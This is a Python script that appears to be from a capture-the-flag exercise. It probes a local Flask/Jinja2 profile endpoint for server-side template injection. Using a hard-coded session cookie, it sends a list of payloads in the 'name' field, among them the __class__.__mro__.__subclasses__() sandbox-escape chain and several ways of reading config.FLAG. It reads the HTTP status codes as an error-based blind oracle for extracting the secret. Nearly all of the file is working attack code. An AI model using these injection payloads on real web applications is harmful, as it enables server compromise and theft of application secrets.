import requests

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def get_status(payload):
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code
    except Exception as e:
        print(f"[!] Error: {e}")
        return None

TRIGGER = "{{''.__class__.__mro__[1].__subclasses__()}}"

# v9 showed: trigger_alone -> 302, if_true_trigger -> 500, if_false_trigger -> 500
# This means TRIGGER alone is safe (302), but inside ANY if block it becomes 500
# regardless of condition. This suggests the template engine pre-parses all blocks.

# New strategy: Use expression-level differences WITHOUT if blocks
# Since {{7*7}} -> 302 and TRIGGER -> 302, we need something that causes 500 at expression level

tests = [
    # Expression-level errors (no if wrapper)
    ("expr_div_zero", "{{1//0}}"),
    ("expr_type_error", "{{'a'*'b'}}"),
    ("expr_attr_missing", "{{undefined_xyz.abc}}"),
    ("expr_index_oob", "{{[1,2][99]}}"),
    ("expr_key_missing", "{{{}['missing']}}"),
    
    # Filter-based errors
    ("filter_int_bad", "{{'abc'|int}}"),
    ("filter_join_non_iter", "{{123|join}}"),
    
    # Config access patterns (expression level)
    ("config_flag_direct", "{{config.FLAG}}"),
    ("config_flag_class", "{{config.FLAG.__class__}}"),
    ("config_flag_len", "{{config.FLAG|length}}"),
    ("config_flag_first", "{{config.FLAG[0]}}"),
    
    # Comparison expressions (should output True/False as string, not error)
    ("cmp_eq_true", "{{1==1}}"),
    ("cmp_eq_false", "{{1==2}}"),
    ("cmp_str_true", "{{'a'=='a'}}"),
    ("cmp_str_false", "{{'a'=='b'}}"),
    
    # Conditional expression (ternary) - Jinja2 supports this
    ("ternary_true", "{{'yes' if 1==1 else 'no'}}"),
    ("ternary_false", "{{'yes' if 1==2 else 'no'}}"),
    
    # Ternary with TRIGGER in branches
    ("ternary_trigger_true", "{{TRIGGER if 1==1 else 'safe'}}".replace("TRIGGER", TRIGGER)),
    ("ternary_trigger_false", "{{TRIGGER if 1==2 else 'safe'}}".replace("TRIGGER", TRIGGER)),
    
    # Ternary with error-triggering expressions
    ("ternary_err_true", "{{1//0 if 1==1 else 1}}"),
    ("ternary_err_false", "{{1//0 if 1==2 else 1}}"),
    
    # String formatting with config.FLAG
    ("fmt_flag", "{{'%s' % config.FLAG}}"),
    ("fmt_flag_slice", "{{config.FLAG[:5]}}"),
]

print("=" * 70)
print(f"{'Test Name':<35} {'Status':>6}")
print("=" * 70)

for name, payload in tests:
    status = get_status(payload)
    marker = ""
    if status == 500:
        marker = " <-- ERROR"
    elif status == 302:
        marker = " <-- OK"
    print(f"{name:<35} {status:>6}{marker}")

print("=" * 70)
print("\n[*] Key insight needed:")
print("Find a pair where ONLY the condition differs and status codes differ.")
print("Ternary expressions ({{x if COND else y}}) may have lazy eval unlike {% if %}")
